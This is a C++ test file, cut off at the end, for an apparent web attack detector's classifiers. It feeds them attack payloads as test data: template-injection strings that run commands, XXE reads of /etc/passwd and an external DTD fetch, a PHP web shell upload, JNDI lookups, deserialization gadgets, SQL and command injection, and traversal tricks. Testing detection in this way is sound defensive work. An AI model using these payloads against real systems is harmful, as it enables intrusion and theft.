// SPDX-License-Identifier: MIT
// The deeper web checks: the shipped word lists (web_data.h), the checks
// for template injection, XXE, NoSQL, PHP, deserialization, redirects and
// CR/LF (http_checks.h), bodies and cookies (http_request.h), and the
// inline check reading headers, cookies and mirrored bodies
// (inline_check.h).
#include <gtest/gtest.h>
#include <pwd.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <unistd.h>

#include <atomic>
#include <cstring>
#include <mutex>
#include <string>
#include <vector>

#include "blocklist.h"
#include "http_checks.h"
#include "http_classifier.h"
#include "inline_check.h"
#include "playbook_runner.h"
#include "rule_engine.h"
#include "test_support.h"
#include "web_data.h"

namespace {

const WebData& data() {
    static auto d = WebData::load({"config/data"});
    return *d;
}
const RuleEngine& rules() {
    static RuleEngine r("config/rules.yaml");
    return r;
}
const HttpClassifier& classifier() {
    static HttpClassifier c(rules());
    return c;
}

// Findings for a request with extra parts.
struct Req {
    std::string target = "/";
    std::vector<std::pair<std::string, std::string>> headers;
    std::string content_type, body;
    int status = 0;
    bool body_only = false;
};
std::vector<HttpFinding> classify(const Req& r) {
    HttpRequest req = make_http_request("POST", r.target, r.status, "Mozilla/5.0", "");
    add_headers(req, r.headers);
    if (!r.body.empty() || !r.content_type.empty()) add_body(req, r.content_type, r.body);
    req.skip_url = r.body_only;
    return classifier().classify(req);
}
const HttpFinding* find(const std::vector<HttpFinding>& fs, const std::string& type) {
    for (const auto& f : fs) {
        if (f.type == type) return &f;
    }
    return nullptr;
}

}  // namespace

// ------------------------------------------------------------ word lists

TEST(WebData, ShippedListsLoad) {
    EXPECT_GT(data().restricted_count, 500u);
    EXPECT_GT(data().os_files.size(), 500u);
    EXPECT_GT(data().shell_commands.size(), 300u);
    EXPECT_GT(data().php_functions.size(), 200u);
    EXPECT_GT(data().java_classes.size(), 50u);
    EXPECT_GT(data().exploit_path_count, 300u);
    std::string problems;
    WebData::load({"/nonexistent"}, &problems);
    EXPECT_NE(problems.find("exploit-paths.txt"), std::string::npos);
}

TEST(WebData, RestrictedFilesAtSegmentBoundaries) {
    bool dot = false;
    EXPECT_EQ(data().restricted_file("/.git/config", dot), ".git/");
    EXPECT_TRUE(dot);
    EXPECT_EQ(data().restricted_file("/app/.env", dot), ".env");
    EXPECT_EQ(data().restricted_file("/.env.local", dot), ".env");
    EXPECT_EQ(data().restricted_file("/x/wp-config.php~", dot), "wp-config.");
    EXPECT_FALSE(dot);
    EXPECT_EQ(data().restricted_file("/blog/.env-tips", dot), "");
    EXPECT_EQ(data().restricted_file("/.well-known/acme-challenge/x", dot), "");
    EXPECT_EQ(data().restricted_file("/my.envelope", dot), "");
    EXPECT_EQ(data().restricted_file("/", dot), "");
    // Nothing secret in these: only counted when answered 4xx.
    EXPECT_EQ(data().restricted_file("/.gitignore", dot), ".gitignore");
    EXPECT_FALSE(dot);
    EXPECT_EQ(data().restricted_file("/x/.gitmodules", dot), ".gitmodules");
    EXPECT_FALSE(dot);
}

// A code site shows every file of a repository under its own address.
TEST(WebData, FilesShownByCodeSitesAreNotTheServers) {
    bool dot = false;
    for (const char* p : {"/asha/app/src/branch/main/.env.example", "/asha/app/raw/commit/5630772e/.npmrc",
                          "/asha/app/blame/tag/v1/deploy/.htaccess", "/asha/app/_edit/main/.env",
                          "/group/sub/app/-/blob/main/.docker/config.json", "/group/app/-/raw/main/.env"}) {
        EXPECT_EQ(data().restricted_file(p, dot), "") << p;
    }
    for (const char* p : {"/src/branch/main/.env", "/.env", "/asha/app/.git/config", "/asha/app/src/.env",
                          "/app/-/.env", "/-/blob/main/.env", "/asha/app.git/.env", "/src/branch/.git/config"}) {
        dot = false;
        EXPECT_NE(data().restricted_file(p, dot), "") << p;
        EXPECT_TRUE(dot) << p;
    }
}

TEST(WebData, ExploitPaths) {
    EXPECT_NE(data().exploit("/api/timelion/run", ""), "");
    EXPECT_NE(data().exploit("/api/timelion/run/x", ""), "");  // a leading part, at a "/"
    EXPECT_EQ(data().exploit("/api/timelion/runner", ""), "");
    EXPECT_EQ(data().exploit("/", ""), "");
    EXPECT_EQ(data().exploit("/index.php", ""), "");  // generic paths need their query
}

// ---------------------------------------------------------------- checks

TEST(HttpChecks, TemplateInjection) {
    int s = 0;
    EXPECT_NE(httpcheck::ssti("{{''.__class__.__mro__[1].__subclasses__()}}", s), "");
    EXPECT_EQ(s, httpscore::kStrong);
    EXPECT_NE(httpcheck::ssti("${T(java.lang.Runtime).getRuntime().exec('id')}", s), "");
    EXPECT_NE(httpcheck::ssti("%{(#_memberAccess['allowStaticMethodAccess']=true)}", s), "");
    EXPECT_NE(httpcheck::ssti("<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}", s), "");
    EXPECT_NE(httpcheck::ssti("{{['id']|filter('system')}}", s), "");
    EXPECT_NE(httpcheck::ssti("<%= system('id') %>", s), "");
    EXPECT_NE(httpcheck::ssti("{{config.items()}}", s), "");
    EXPECT_NE(httpcheck::ssti("{{7*7}}", s), "");
    EXPECT_EQ(s, httpscore::kWeak);
    EXPECT_NE(httpcheck::ssti("java.lang.ProcessBuilder", s, &data()), "");
    EXPECT_EQ(s, httpscore::kStrong);
    for (const char* ok : {"Hello {{ name }}", "{{user.first_name}} wrote", "price ${amount}", "1*2=2", "#{id}",
                           "a__b__c", "class: hero"}) {
        EXPECT_EQ(httpcheck::ssti(ok, s, &data()), "") << ok;
    }
}

TEST(HttpChecks, XmlExternalEntities) {
    int s = 0;
    EXPECT_NE(httpcheck::xxe("<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><x>&xxe;</x>", s), "");
    EXPECT_NE(httpcheck::xxe("<!DOCTYPE x [<!ENTITY % r SYSTEM \"http://198.51.100.7/e.dtd\"> %r;]>", s), "");
    EXPECT_NE(httpcheck::xxe("<r xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"/etc/passwd\"/></r>", s), "");
    EXPECT_NE(httpcheck::xxe("<!ENTITY a \"x\"><!ENTITY b \"&a;&a;\"><!ENTITY c \"&b;&b;\">", s), "");
    EXPECT_EQ(s, httpscore::kWeak);
    EXPECT_EQ(httpcheck::xxe("<!DOCTYPE html><p>hi</p>", s), "");
    EXPECT_EQ(httpcheck::xxe("<note><to>a</to></note>", s), "");
}

TEST(HttpChecks, NoSqlInjection) {
    int s = 0;
    EXPECT_NE(httpcheck::nosqli_name("password[$ne]"), "");
    EXPECT_NE(httpcheck::nosqli_name("user[ $regex ]"), "");
    EXPECT_EQ(httpcheck::nosqli_name("price[min]"), "");
    EXPECT_EQ(httpcheck::nosqli_name("$5"), "");
    EXPECT_NE(httpcheck::nosqli_value("{\"$ne\": null}"), "");
    EXPECT_NE(httpcheck::nosqli_value("a'; return true; var b='"), "");
    EXPECT_EQ(httpcheck::nosqli_value("$5 off, {sale}"), "");
    EXPECT_NE(httpcheck::nosqli_key("$where", s), "");
    EXPECT_EQ(s, httpscore::kStrong);
    EXPECT_NE(httpcheck::nosqli_key("$gt", s), "");
    EXPECT_EQ(s, httpscore::kWeak);
    EXPECT_EQ(httpcheck::nosqli_key("$schema", s), "");
    EXPECT_EQ(httpcheck::nosqli_key("price", s), "");
}

TEST(HttpChecks, PhpCode) {
    int s = 0;
    EXPECT_EQ(httpcheck::php("x;system('id');", s), "system()");
    EXPECT_EQ(s, httpscore::kStrong);
    EXPECT_NE(httpcheck::php("<?php echo 1; ?>", s), "");
    EXPECT_NE(httpcheck::php("${@print(md5(1))}", s), "");
    EXPECT_EQ(httpcheck::php("shell_exec /**/ ('ls')", s), "shell_exec()");
    EXPECT_NE(httpcheck::php("array_reduce(x)", s, &data()), "");  // a CRS function name: weak
    EXPECT_EQ(s, httpscore::kWeak);
    for (const char* ok : {"name(asc)", "count(*)", "the system is down", "my.system(x)", "file_systems()",
                           "Ecosystem(s)"}) {
        EXPECT_EQ(httpcheck::php(ok, s, &data()), "") << ok;
    }
    EXPECT_NE(httpcheck::php_upload("shell.php"), "");
    EXPECT_NE(httpcheck::php_upload("shell.php.jpg"), "");
    EXPECT_NE(httpcheck::php_upload("x.PHTML"), "");
    EXPECT_EQ(httpcheck::php_upload("photo.jpg"), "");
    EXPECT_EQ(httpcheck::php_upload("phpinfo-notes.txt"), "");
}

TEST(HttpChecks, Deserialization) {
    int s = 0;
    // A Java stream naming commons-collections' InvokerTransformer
    EXPECT_NE(httpcheck::deserialization(
                  "rO0ABXNyADpvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMuZnVuY3RvcnMuSW52b2tlclRyYW5zZm9ybWVy", s),
              "");
    EXPECT_EQ(s, httpscore::kStrong);
    EXPECT_NE(httpcheck::deserialization("rO0ABXNyABNqYXZhLnV0aWwuQXJyYXlMaXN0", s), "");  // ArrayList
    EXPECT_EQ(s, httpscore::kWeak);
    EXPECT_NE(httpcheck::deserialization("aced00057372", s), "");
    EXPECT_NE(httpcheck::deserialization("O:8:\"stdClass\":1:{s:1:\"a\";i:1;}", s), "");
    EXPECT_EQ(s, httpscore::kStrong);
    EXPECT_NE(httpcheck::deserialization("!!python/object/apply:os.system [\"id\"]", s), "");
    EXPECT_NE(httpcheck::deserialization("{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://x\"}", s), "");
    EXPECT_NE(httpcheck::deserialization("{\"$type\":\"System.Windows.Data.ObjectDataProvider, PresentationFramework\"}", s), "");
    // pickle protocol 4 of os.system("id"), in Base64
    EXPECT_NE(httpcheck::deserialization("gASVHQAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==", s), "");
    for (const char* ok : {"a:1:{i:0;s:3:\"abc\";}", "{\"@type\":\"Person\",\"name\":\"Ada\"}",
                           "BAh7BkkiD3Nlc3Npb25faWQGOgZFVA==", "gAJ9cQAu", "rO0", "Order:1:{x}"}) {
        EXPECT_EQ(httpcheck::deserialization(ok, s), "") << ok;
    }
}

TEST(HttpChecks, OpenRedirects) {
    int s = 0;
    EXPECT_NE(httpcheck::open_redirect("next", "/\\evil.example", "shop.example", s), "");
    EXPECT_EQ(s, httpscore::kStrong);
    EXPECT_NE(httpcheck::open_redirect("url", "https://shop.example@evil.example/", "shop.example", s), "");
    EXPECT_NE(httpcheck::open_redirect("return", "////evil.example", "", s), "");
    EXPECT_NE(httpcheck::open_redirect("redirect", "https:/\\evil.example", "", s), "");
    EXPECT_NE(httpcheck::open_redirect("next", "//evil.example/x", "shop.example", s), "");
    EXPECT_EQ(s, httpscore::kWeak);
    EXPECT_EQ(httpcheck::open_redirect("next", "//shop.example/cart", "shop.example", s), "");
    EXPECT_EQ(httpcheck::open_redirect("next", "/account", "shop.example", s), "");
    EXPECT_EQ(httpcheck::open_redirect("url", "https://partner.example/offer", "shop.example", s), "");
    EXPECT_EQ(httpcheck::open_redirect("title", "//evil.example", "shop.example", s), "");  // not a redirect parameter
}

TEST(HttpChecks, LineBreakInjection) {
    EXPECT_NE(httpcheck::crlf("en\r\nSet-Cookie: admin=1"), "");
    EXPECT_NE(httpcheck::crlf("x\nLocation: http://evil"), "");
    EXPECT_NE(httpcheck::crlf("a\r\nGET /admin HTTP/1.1"), "");
    EXPECT_EQ(httpcheck::crlf("Hello\r\nNote: see you"), "");
    EXPECT_EQ(httpcheck::crlf("line one\nline two"), "");
}

// --------------------------------------------------------- request parts

TEST(HttpBody, FormJsonMultipart) {
    HttpRequest r = make_http_request("POST", "/x", 0, "", "");
    add_body(r, "application/x-www-form-urlencoded; charset=UTF-8", "a=1&b=x%27+OR+1%3D1");
    ASSERT_EQ(r.body_args.size(), 2u);
    EXPECT_EQ(r.body_args[1].second, "x' OR 1=1");

    HttpRequest j = make_http_request("POST", "/x", 0, "", "");
    add_body(j, "application/json", R"({"user":"ada","pass":{"$ne":null},"list":["a\"b","\u0041"]})");
    EXPECT_EQ(j.body_keys, (std::vector<std::string>{"user", "pass", "$ne", "list"}));
    ASSERT_EQ(j.body_args.size(), 3u);
    EXPECT_EQ(j.body_args[0], (std::pair<std::string, std::string>{"user", "ada"}));
    EXPECT_EQ(j.body_args[1].second, "a\"b");
    EXPECT_EQ(j.body_args[2].second, "A");

    HttpRequest m = make_http_request("POST", "/up", 0, "", "");
    const std::string mp = "--XyZ\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nholiday\r\n"
                           "--XyZ\r\nContent-Disposition: form-data; name=\"file\"; filename=\"shell.php\"\r\n"
                           "Content-Type: application/octet-stream\r\n\r\n<?php system($_GET['c']); ?>\r\n--XyZ--\r\n";
    add_body(m, "multipart/form-data; boundary=XyZ", mp);
    ASSERT_EQ(m.body_args.size(), 1u);
    EXPECT_EQ(m.body_args[0], (std::pair<std::string, std::string>{"title", "holiday"}));
    EXPECT_EQ(m.uploads, (std::vector<std::string>{"shell.php"}));
}

TEST(HttpBody, DeepJsonAndBigBodiesAreSafe) {
    HttpRequest r = make_http_request("POST", "/x", 0, "", "");
    std::string deep(200000, '[');
    add_body(r, "application/json", deep + "\"x\"");
    EXPECT_LE(r.body.size(), HttpRequest::kMaxBody);  // cut, no recursion to overflow
    HttpRequest bad = make_http_request("POST", "/x", 0, "", "");
    add_body(bad, "application/json", "{\"a\":\"unterminated");
    EXPECT_TRUE(bad.body_args.empty());
}

TEST(HttpBody, CookiesAndHeaders) {
    HttpRequest r = make_http_request("GET", "/", 0, "", "");
    add_headers(r, {{"Cookie", "a=1; uid=1%27%20OR%20%271%27=%271; q=\"quoted\""},
                    {"Host", "Shop.Example:8443"},
                    {"X-Forwarded-For", "203.0.113.5"},
                    {"User-Agent", "curl/8"}});
    ASSERT_EQ(r.cookies.size(), 3u);
    EXPECT_EQ(r.cookies[1].second, "1' OR '1'='1");
    EXPECT_EQ(r.cookies[2].second, "quoted");
    EXPECT_EQ(r.host, "shop.example");
    EXPECT_EQ(r.user_agent, "curl/8");
    ASSERT_EQ(r.headers.size(), 1u);
    EXPECT_EQ(r.headers[0].first, "x-forwarded-for");
    HttpRequest v6 = make_http_request("GET", "/", 0, "", "");
    add_headers(v6, {{"host", "[2001:db8::1]:443"}});
    EXPECT_EQ(v6.host, "[2001:db8::1]");
}

// ------------------------------------------------------------ classifier

TEST(WebDepth, WhereEachFindingCameFrom) {
    auto fs = classify({.headers = {{"Cookie", "uid=1' OR '1'='1"}}});
    ASSERT_NE(find(fs, "http_sqli"), nullptr);
    EXPECT_EQ(find(fs, "http_sqli")->where, "cookie uid");
    EXPECT_EQ(find(fs, "http_sqli")->score, httpscore::kWeak);  // cookies: weak for SQL and XSS

    fs = classify({.headers = {{"X-Api-Version", "${jndi:ldap://x/a}"}}});
    ASSERT_NE(find(fs, "http_jndi"), nullptr);
    EXPECT_EQ(find(fs, "http_jndi")->where, "header x-api-version");
    EXPECT_EQ(find(fs, "http_jndi")->score, httpscore::kStrong);

    fs = classify({.headers = {{"X-Forwarded-For", "1' AND SLEEP(5)-- "}}});
    ASSERT_NE(find(fs, "http_sqli"), nullptr);
    EXPECT_EQ(find(fs, "http_sqli")->where, "header x-forwarded-for");

    fs = classify({.headers = {{"Cookie", "state=rO0ABXNyADpvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMuZnVuY3RvcnMuSW52b2tlclRyYW5zZm9ybWVy"}}});
    ASSERT_NE(find(fs, "http_deserialization"), nullptr);
    EXPECT_EQ(find(fs, "http_deserialization")->score, httpscore::kStrong);

    fs = classify({.content_type = "application/xml",
                   .body = "<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>",
                   .body_only = true});
    ASSERT_NE(find(fs, "http_xxe"), nullptr);
    EXPECT_EQ(find(fs, "http_xxe")->where, "body");

    fs = classify({.content_type = "application/json", .body = R"({"user":"admin","pass":{"$ne":""}})", .body_only = true});
    ASSERT_NE(find(fs, "http_nosqli"), nullptr);

    fs = classify({.content_type = "application/x-www-form-urlencoded", .body = "q=php+system()+example", .body_only = true});
    ASSERT_NE(find(fs, "http_php"), nullptr);
    EXPECT_EQ(find(fs, "http_php")->score, httpscore::kFreeText);  // a search box
}

TEST(WebDepth, BodyCopyLeavesTheUrlToTheLog) {
    // The mirror's request has the path and query too; the access log
    // reports those, so they must not count twice.
    auto fs = classify({.target = "/item?id=1'+OR+'1'='1", .body = "a=1", .body_only = true});
    EXPECT_EQ(find(fs, "http_sqli"), nullptr);
    fs = classify({.target = "/item?id=1'+OR+'1'='1", .body = "a=1"});
    EXPECT_NE(find(fs, "http_sqli"), nullptr);
}

TEST(WebDepth, SensitiveFilesAndExploitProbes) {
    auto fs = classify({.target = "/.git/config"});
    ASSERT_NE(find(fs, "http_sensitive_file"), nullptr);
    EXPECT_EQ(find(fs, "http_sensitive_file")->score, httpscore::kStrong);
    fs = classify({.target = "/backup/config.php.bak", .status = 404});
    ASSERT_NE(find(fs, "http_sensitive_file"), nullptr);
    EXPECT_EQ(find(fs, "http_sensitive_file")->score, httpscore::kWeak);
    // a real file people download (config.xml answered 200) isn't counted
    EXPECT_EQ(find(classify({.target = "/files/logstash/config.xml", .status = 200}), "http_sensitive_file"), nullptr);
    // a dotfile counts whatever the answer
    EXPECT_NE(find(classify({.target = "/.env", .status = 200}), "http_sensitive_file"), nullptr);
    EXPECT_EQ(find(classify({.target = "/api/timelion/run", .status = 404}), "http_exploit")->score, httpscore::kWeak);
    EXPECT_EQ(find(classify({.target = "/api/timelion/run", .status = 200}), "http_exploit"), nullptr);
    EXPECT_EQ(find(classify({.target = "/api/timelion/run", .status = 0}), "http_exploit"), nullptr);  // inline: no status yet
}

TEST(WebDepth, CommandsFromTheCoreRuleSetList) {
    EXPECT_NE(HttpClassifier::command_injection(";netstat -an", &data()), "");
    EXPECT_NE(HttpClassifier::command_injection("x; /usr/bin/nmap 10.0.0.1", &data()), "");
    EXPECT_EQ(HttpClassifier::command_injection("rock & roll", &data()), "");
    EXPECT_EQ(HttpClassifier::command_injection("salt & pepper -spicy", &data()), "");
    int score = 0;
    EXPECT_NE(HttpClassifier::traversal_in_value("../../.bash_history", &score, &data()), "");
    EXPECT_EQ(score, httpscore::kStrong);
}

TEST(WebDepth, OrdinaryBrowsingStaysQuiet) {
    const std::vector<Req> ok = {
        {.headers = {{"Cookie", "_ga=GA1.2.1234567890.1700000000; theme=dark; cart=%7B%22items%22%3A2%7D"},
                     {"Accept", "text/html,application/xhtml+xml"},
                     {"Accept-Language", "en-GB,en;q=0.9"}}},
        {.headers = {{"Cookie", "session=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.c2lnbmF0dXJl"}}},
        {.headers = {{"Cookie", "_rails_session=BAh7BkkiD3Nlc3Npb25faWQGOgZFVA%3D%3D--abc123"}}},
        {.content_type = "application/x-www-form-urlencoded",
         .body = "name=Ada+Lovelace&email=ada%40example.com&message=Hello%21%0D%0ANote%3A+see+you+at+3pm",
         .body_only = true},
        {.content_type = "application/json",
         .body = R"({"title":"Q3 report","tags":["finance","2026"],"price":{"amount":12.5,"currency":"EUR"}})",
         .body_only = true},
        {.content_type = "application/json", .body = R"({"@context":"https://schema.org","@type":"Person","name":"Ada"})",
         .body_only = true},
        {.target = "/login?next=%2Faccount%2Forders&lang=en"},
        {.target = "/.well-known/security.txt"},
    };
    for (const auto& r : ok) {
        const auto fs = classify(r);
        for (const auto& f : fs) {
            EXPECT_LT(f.score, httpscore::kWeak) << f.type << " at " << f.where << ": " << f.detail << " in "
                                                 << r.target << " " << r.body;
        }
    }
}

// ---------------------------------------------------------- inline check

TEST(InlineDepth, ParsesHeadersAndKeepsCredentialsOut) {
    inlinecheck::Question q;
    bool keep = false;
    ASSERT_TRUE(inlinecheck::parse_question(
        "POST /mirror?x=1 HTTP/1.0\r\nHost: localhost\r\nX-Original-URI: /login\r\nX-Original-Host: Shop.Example\r\n"
        "X-Request-Id: abc123\r\nX-Real-IP: 203.0.113.7\r\nContent-Type: application/json\r\nContent-Length: 17\r\n"
        "Cookie: a=1\r\nAuthorization: Basic c2VjcmV0\r\nX-Custom: v\r\n\r\n",
        q, keep));
    EXPECT_TRUE(q.mirror);
    EXPECT_EQ(q.host, "Shop.Example");
    EXPECT_EQ(q.request_id, "abc123");
    EXPECT_EQ(q.content_length, 17u);
    EXPECT_EQ(q.content_type, "application/json");
    for (const auto& [n, v] : q.headers) {
        EXPECT_NE(n, "authorization");
        EXPECT_NE(n, "host");
    }
    inlinecheck::Question check;
    ASSERT_TRUE(inlinecheck::parse_question("GET / HTTP/1.0\r\nX-Original-URI: /\r\n\r\n", check, keep));
    EXPECT_FALSE(check.mirror);
}

TEST(InlineDepth, BodiesOverTheSocketBecomeEventsOnce) {
    const std::string path = tmp_path("inline_depth_") + std::to_string(getpid()) + ".sock";
    std::string err;
    const int lfd = inlinecheck::open_socket(path, err);
    ASSERT_GE(lfd, 0) << err;
    static PlaybookRunner runner{"config/playbooks.yaml", "config/known_ips.txt", "config/blocklist.txt",
                                 nullptr, nullptr, nullptr, nullptr, nullptr};
    BlockList blocks(-1, -1, -1, -1, {"192.0.2.0/24"});
    std::atomic<bool> enforce{true};
    auto cls = std::make_shared<const HttpClassifier>(rules());
    std::mutex m;
    std::vector<Event> events;
    inlinecheck::Server server(
        lfd, std::make_shared<const inlinecheck::Rules>(inlinecheck::rules_for(rules(), runner.playbooks())),
        [&] { return cls; }, blocks, enforce,
        [&](const Event& e) {
            std::lock_guard<std::mutex> l(m);
            events.push_back(e);
        },
        {std::to_string(getuid())});  // these tests are the web server here
    auto ask = [&](const std::vector<std::string>& pieces) {
        const int fd = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
        sockaddr_un a{};
        a.sun_family = AF_UNIX;
        std::strncpy(a.sun_path, path.c_str(), sizeof a.sun_path - 1);
        if (connect(fd, reinterpret_cast<sockaddr*>(&a), sizeof a) != 0) return std::string("connect failed");
        for (const auto& p : pieces) {
            send(fd, p.data(), p.size(), MSG_NOSIGNAL);
            usleep(2000);  // arrives in pieces, as from nginx
        }
        shutdown(fd, SHUT_WR);
        std::string out;
        char buf[512];
        ssize_t n;
        while ((n = recv(fd, buf, sizeof buf, 0)) > 0) out.append(buf, static_cast<std::size_t>(n));
        close(fd);
        return out;
    };
    auto mirror = [](const std::string& id, const std::string& ip, const std::string& body) {
        return "POST /mirror HTTP/1.0\r\nX-Original-URI: /login\r\nX-Real-IP: " + ip + "\r\nX-Request-Id: " + id +
               "\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " + std::to_string(body.size()) +
               "\r\n\r\n";
    };
    const std::string attack = "user=admin&pass=x%27+OR+1%3D1--+";
    // the head, then the body in two pieces
    EXPECT_EQ(ask({mirror("r1", "203.0.113.20", attack), attack.substr(0, 10), attack.substr(10)}).rfind("HTTP/1.1 204", 0), 0u);
    // the same request again (nginx after an internal redirect): not counted twice
    EXPECT_EQ(ask({mirror("r1", "203.0.113.20", attack) + attack}).rfind("HTTP/1.1 204", 0), 0u);
    // a body larger than is read: answered after the whole of it, nothing found in the part read
    const std::string big = "a=" + std::string(HttpRequest::kMaxBody + 5000, 'x');
    EXPECT_EQ(ask({mirror("r2", "203.0.113.21", big) + big}).rfind("HTTP/1.1 204", 0), 0u);
    // the header check: a cookie attack, asked twice for one request
    const std::string check = "GET / HTTP/1.0\r\nX-Original-URI: /\r\nX-Real-IP: 203.0.113.22\r\nX-Request-Id: r3\r\n"
                              "Cookie: uid=1%27%20OR%20%271%27=%271\r\n\r\n";
    EXPECT_EQ(ask({check}).rfind("HTTP/1.1 204", 0), 0u);  // weak: not refused
    EXPECT_EQ(ask({check}).rfind("HTTP/1.1 204", 0), 0u);
    // keep-alive after a body: the next question is answered too
    const std::string two = ask({"POST /mirror HTTP/1.1\r\nX-Original-URI: /x\r\nX-Real-IP: 203.0.113.23\r\n"
                                 "Content-Length: 3\r\n\r\na=1"
                                 "GET / HTTP/1.1\r\nX-Original-URI: /\r\nX-Real-IP: 203.0.113.23\r\n\r\n"});
    EXPECT_NE(two.find("HTTP/1.1 204"), two.rfind("HTTP/1.1 204")) << two;

    std::lock_guard<std::mutex> l(m);
    int body_sqli = 0, cookie_sqli = 0;
    for (const auto& e : events) {
        if (e.type == "http_sqli" && e.src_ip == "203.0.113.20") {
            body_sqli++;
            EXPECT_EQ(e.detail.rfind("body pass", 0), 0u) << e.detail;
            EXPECT_EQ(e.source, "inline");
        }
        if (e.type == "http_sqli" && e.src_ip == "203.0.113.22") cookie_sqli++;
        EXPECT_NE(e.src_ip, "203.0.113.21") << e.type << " " << e.detail;
    }
    EXPECT_EQ(body_sqli, 1);
    EXPECT_EQ(cookie_sqli, 1);
    EXPECT_EQ(server.bodies_checked(), 3u);
    unlink(path.c_str());
}

// The checks skip work on values that can't match; the words they skip on
// must cover every Core Rule Set Java class.
TEST(HttpChecks, ShortcutsCoverTheLists) {
    for (const auto& cls : data().java_classes) {
        int s = 0;
        EXPECT_NE(httpcheck::ssti(cls, s, &data()), "") << cls;
    }
}

TEST(HttpChecks, ScriptBeyondLibinjection) {
    EXPECT_NE(httpcheck::xss_extra("<x onxxx=alert(1)>"), "");
    EXPECT_NE(httpcheck::xss_extra("\\'-alert(1)//"), "");
    EXPECT_NE(httpcheck::xss_extra("\";confirm(document.domain)//"), "");
    EXPECT_NE(httpcheck::xss_extra("top['al\\x65rt'](1)"), "");  // after escapes: top['alert'](1)
    EXPECT_NE(httpcheck::xss_extra("al\\u0065rt(1)"), "");
    EXPECT_EQ(httpcheck::js_unescape("a\\u0041\\x42\\103"), "aABC");
    for (const char* ok : {"please confirm (yes/no)", "an alert(ness) test", "<b>bold</b> and online=yes", "print(s)",
                           "red alert", "use print('x') in python"}) {
        EXPECT_EQ(httpcheck::xss_extra(ok), "") << ok;
    }
}

TEST(HttpChecks, SqlBeyondLibinjection) {
    EXPECT_NE(httpcheck::sql_extra(") and 0=benchmark(3000000,MD5(1)) /*"), "");
    EXPECT_NE(httpcheck::sql_extra("1;waitfor delay '0:0:5'--"), "");
    EXPECT_NE(httpcheck::sql_extra("1'||pg_sleep(5)--"), "");
    EXPECT_NE(httpcheck::sql_extra("'; exec master..xp_cmdshell 'ping x'--"), "");
    EXPECT_NE(httpcheck::sql_extra("1 union select load_file('/etc/passwd')"), "");
    for (const char* ok : {"sleep (quality and hours)", "Waitfor it", "bulk insertion of photos", "benchmarks 2026",
                           "how to sleep better", "a backup of the database"}) {
        EXPECT_EQ(httpcheck::sql_extra(ok), "") << ok;
    }
}

TEST(WebDepth, TraversalThroughLookalikesAndBadBytes) {
    int s = 0;
    EXPECT_NE(HttpClassifier::traversal_in_value("..\xE2\x88\x95..\xE2\x88\x95" "etc/passwd", &s), "");  // U+2215
    EXPECT_NE(HttpClassifier::traversal_in_value("..\xC0/..\xC0/..\xC0/etc\xC0/passwd", &s), "");      // %c0%2f
    EXPECT_NE(HttpClassifier::traversal_in_value("..\xC1%pc..\xC1%pc" "etc\xC1%pcpasswd", &s), "");      // %c1%pc
    EXPECT_NE(HttpClassifier::traversal_in_value("\xEF\xBC\x8E\xEF\xBC\x8E/\xEF\xBC\x8E\xEF\xBC\x8E/\xEF\xBC\x8E\xEF\xBC\x8E/x", &s), "");
    EXPECT_EQ(HttpClassifier::traversal_in_value("caf\xC3\xA9 \xE2\x80\x94 menu", &s), "");  // ordinary UTF-8
}

TEST(HttpChecks, MoreTemplateNoSqlAndRedirectForms) {
    int s = 0;
    for (const char* v : {"${self.module.runtime.util.os.system(\"id\")}", "{{''.class.mro()[1].subclasses()}}",
                          "{{dump(app)}}", "{{app.request.server.all|join(',')}}", "{{ config.iteritems() }}"}) {
        EXPECT_NE(httpcheck::ssti(v, s), "") << v;
        EXPECT_EQ(s, httpscore::kStrong) << v;
    }
    for (const char* v : {"{{ request }}", "{{self}}", "{$smarty.version}", "{% debug %}"}) {
        EXPECT_NE(httpcheck::ssti(v, s), "") << v;
        EXPECT_EQ(s, httpscore::kWeak) << v;
    }
    for (const char* ok : {"{{ name }}", "the os.path module", "app request form", "{% raw"}) {
        EXPECT_EQ(httpcheck::ssti(ok, s), "") << ok;
    }
    for (const char* v : {"', $where: '1 == 1'", "', $or: [ {}, { 'a':'a", "db.injection.insert({success:1});",
                          "';sleep(5000);'", "';return 'a'=='a' && ''=='", "\";return(true);var xyz='a"}) {
        EXPECT_NE(httpcheck::nosqli_value(v), "") << v;
    }
    for (const char* ok : {"$5 or $10", "where: here", "return policy", "db.example.com"}) {
        EXPECT_EQ(httpcheck::nosqli_value(ok), "") << ok;
    }
    for (const char* v : {"https:evil.example", "/https://evil.example/", "/javascript:alert(1)", "//0xd83ad6ce/",
                          "http://3627734734/", "//0xd8.0x3a.0xd6.0xce"}) {
        EXPECT_NE(httpcheck::open_redirect("next", v, "shop.example", s), "") << v;
        EXPECT_EQ(s, httpscore::kStrong) << v;
    }
    for (const char* ok : {"/account", "https://partner.example/x", "/search?q=https", "//shop.example/cart"}) {
        EXPECT_EQ(httpcheck::open_redirect("next", ok, "shop.example", s), "") << ok;
    }
}

// The socket is open to every local user; only root and the web server's
// account may turn what they send into events (and blocks).
TEST(InlineDepth, OtherLocalUsersCantGetAnyoneBlocked) {
    // in /tmp itself: the other user must be able to reach it
    const std::string path = "/tmp/xdp-engine-peer-" + std::to_string(getpid()) + ".sock";
    std::string err;
    const int lfd = inlinecheck::open_socket(path, err);
    ASSERT_GE(lfd, 0) << err;
    static PlaybookRunner runner{"config/playbooks.yaml", "config/known_ips.txt", "config/blocklist.txt",
                                 nullptr, nullptr, nullptr, nullptr, nullptr};
    BlockList blocks(-1, -1, -1, -1, {});
    std::atomic<bool> enforce{true};
    auto cls = std::make_shared<const HttpClassifier>(rules());
    std::atomic<int> events{0};
